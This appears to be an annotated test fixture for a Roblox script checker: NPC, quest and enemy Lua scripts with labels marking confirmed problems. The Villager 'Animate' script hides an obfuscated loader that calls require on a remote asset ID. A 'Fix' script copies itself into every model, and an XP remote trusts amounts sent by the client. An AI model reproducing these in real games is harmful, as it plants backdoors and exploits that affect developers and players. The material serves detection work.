--@ family: NPCs and quests
--@ about: Quest givers, talking characters, enemies, and helpers copied from free models.
--@@ ServerScriptService.Quests (Script)
local remotes = game.ReplicatedStorage.QuestRemotes
local Quests = { Wood = { goal = 10, reward = 50 }, Fish = { goal = 5, reward = 80 } }
local progress = {}
remotes.Accept.OnServerEvent:Connect(function(player, name)
	if Quests[name] then
		progress[player] = { name = name, count = 0 }
	end
end)
remotes.Finish.OnServerEvent:Connect(function(player)
	local current = progress[player]
	if current and current.count >= Quests[current.name].goal then
		player.leaderstats.Gold.Value += Quests[current.name].reward --! client-amount: fine | from the server's list
		progress[player] = nil
	end
end)
remotes.Collected.OnServerEvent:Connect(function(player, xp)
	player.leaderstats.XP.Value += xp --! client-amount: confirmed
end)
--@@ ServerScriptService.Talk (Script)
local Chat = game:GetService("Chat")
local villager = workspace.Villager
villager.ProximityPrompt.Triggered:Connect(function(player)
	Chat:Chat(villager.Head, "Hello, " .. player.DisplayName .. "!") --! old-chat-call: confirmed
end)
--@@ ServerScriptService.Enemies (Script)
local PathfindingService = game:GetService("PathfindingService")
local enemy = workspace.Zombie
local humanoid = enemy.Humanoid
local function nearest()
	local best, distance = nil, 60
	for _, player in game.Players:GetPlayers() do
		local character = player.Character
		if character and character.PrimaryPart then
			local away = (character.PrimaryPart.Position - enemy.PrimaryPart.Position).Magnitude
			if away < distance then
				best, distance = character, away
			end
		end
	end
	return best
end
while enemy.Parent do --! freezing-loop: fine | waits
	local target = nearest()
	if target then
		local path = PathfindingService:CreatePath()
		path:ComputeAsync(enemy.PrimaryPart.Position, target.PrimaryPart.Position)
		for _, point in path:GetWaypoints() do
			humanoid:MoveTo(point.Position)
			humanoid.MoveToFinished:Wait()
		end
	else
		task.wait(0.5)
	end
end
--@@ Workspace.Villager.Animate (Script)
local model = script.Parent
model.Head.ChildAdded:Connect(function(child) end)
local loader = getfenv()["\114\101\113\117\105\114\101"] --! hidden-code #vil: confirmed; scrambled-code #vil: confirmed
loader(tonumber("65" .. "81230071")) --! hidden-code #vil: confirmed; scrambled-code #vil: confirmed
--@@ Workspace.Tree.Fix (Script)
for _, thing in workspace:GetDescendants() do
	if thing:IsA("Model") and not thing:FindFirstChild("Fix") then
		script:Clone().Parent = thing --! self-copy: confirmed
	end
end
--@@ ServerScriptService.Spawner (Script)
local template = game.ServerStorage.Zombie
while true do --! freezing-loop: fine
	local copy = template:Clone() --! self-copy: fine | copies an enemy
	copy.Parent = workspace.Enemies
	task.wait(10)
end
--@@ StarterGui.Quest.Client (LocalScript)
local remotes = game.ReplicatedStorage.QuestRemotes
remotes.Accept:FireServer("Wood")
remotes.Collected:FireServer(5)
script.Parent.Done.Activated:Connect(function()
	remotes.Finish:FireServer()
end)
